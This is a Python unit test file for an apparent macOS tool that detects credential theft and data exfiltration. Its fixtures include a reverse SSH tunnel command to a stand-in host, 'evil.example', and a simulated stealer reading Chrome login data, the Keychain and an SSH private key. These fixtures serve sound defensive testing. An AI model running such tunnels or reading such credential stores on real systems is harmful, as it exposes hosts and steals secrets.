import unittest

from antiteleware import classify, collect_macos as cm, detect

LSOF_I = (
    "p4242\n"
    "cGoogle Chrome H\n"       # app name with spaces -- -F handles it
    "f30\n"
    "n192.168.1.5:54321->140.82.112.3:443\n"
    "p900\n"
    "cssh\n"
    "f3\n"
    "n10.0.0.2:49200->93.184.216.34:22\n"
    "p5\n"
    "cloopbackd\n"
    "f7\n"
    "n127.0.0.1:5000->127.0.0.1:6000\n"     # loopback kept (classified benign later)
)

PS_COMM = (
    "  4242    1 501 ??  /Applications/Google Chrome.app/Contents/MacOS/Google Chrome\n"
    "   900  800 501 s000 /usr/bin/ssh\n"
)
PS_CMD = (
    "4242 /Applications/Google Chrome.app/Contents/MacOS/Google Chrome --type=renderer\n"
    "900 ssh -R 9000:localhost:22 evil.example\n"
)
LSOF_FILES = (
    "p4242\n"
    "f30\ntREG\nn/Users/u/Library/Application Support/Google/Chrome/Default/Login Data\n"
    "f31\ntREG\nn/Users/u/Documents/notes.txt\n"
    "p900\n"
    "f3\ntREG\nn/Users/u/.ssh/id_ed25519\n"
)


class TestParsers(unittest.TestCase):
    def test_conns(self):
        conns = cm.parse_conns(LSOF_I)
        self.assertEqual(len(conns), 3)
        chrome = next(c for c in conns if c["pid"] == 4242)
        self.assertEqual(chrome["rem_ip"], "140.82.112.3")
        self.assertEqual(chrome["rem_port"], 443)
        self.assertEqual(chrome["comm"], "Google Chrome H")

    def test_ipv6_name(self):
        conns = cm.parse_conns("p1\nccurl\nf3\nn[fe80::1]:500->[2606:4700::1]:443\n")
        self.assertEqual(conns[0]["rem_ip"], "2606:4700::1")
        self.assertEqual(conns[0]["rem_port"], 443)

    def test_ps_comm_and_cmd(self):
        info = cm.parse_ps_comm(PS_COMM)
        self.assertEqual(info[4242]["exe"],
                         "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
        self.assertEqual(info[4242]["tty_nr"], 0)   # ?? -> no controlling tty
        self.assertEqual(info[900]["tty_nr"], -1)   # s000 -> has tty
        self.assertEqual(info[900]["ppid"], 800)
        self.assertEqual(cm.parse_ps_cmd(PS_CMD)[900], "ssh -R 9000:localhost:22 evil.example")

    def test_open_files_reg_only(self):
        files = cm.parse_open_files(LSOF_FILES)
        self.assertIn("/Users/u/.ssh/id_ed25519", files[900])
        self.assertEqual(len(files[4242]), 2)


class TestMacSensitive(unittest.TestCase):
    def test_keychain_and_safari(self):
        cats = {h["category"] for h in classify.sensitive_hits([
            "/Users/u/Library/Keychains/login.keychain-db",
            "/Users/u/Library/Containers/com.apple.Safari/Data/Library/Cookies/Cookies.binarycookies"])}
        self.assertEqual(cats, {"keychain", "browser_cookies"})

    def test_securityd_allowlisted_for_keychain(self):
        hits = classify.sensitive_hits(["/Users/u/Library/Keychains/login.keychain-db"])
        self.assertEqual(classify.unexpected_sensitive(hits, "securityd"), [])
        self.assertEqual(len(classify.unexpected_sensitive(hits, "python3")), 1)


class TestEndToEnd(unittest.TestCase):
    def test_observation_scores(self):
        # build a mac obs the way snapshot() would, then score it: chrome reading
        # its OWN Login Data must NOT flag (vendor-anchored + known reader)
        chrome = {"pid": 4242, "comm": "Google Chrome", "exe": "/Applications/x",
                  "tty_nr": 0, "uid": 501, "ppid": 1, "rem_ip": "140.82.112.3",
                  "rem_port": 443,
                  "open_files": ["/Users/u/Library/Application Support/Google/Chrome/Default/Login Data"]}
        f = detect.score_observation(chrome)
        self.assertNotIn("sensitive_access", f["signals"])
        # a python stealer reading the same store + egress -> critical
        stealer = dict(chrome, comm="python3", exe="/tmp/s")
        f2 = detect.score_observation(stealer)
        self.assertIn("CORRELATION:exfil_of_sensitive_data", f2["signals"])


if __name__ == "__main__":
    unittest.main()
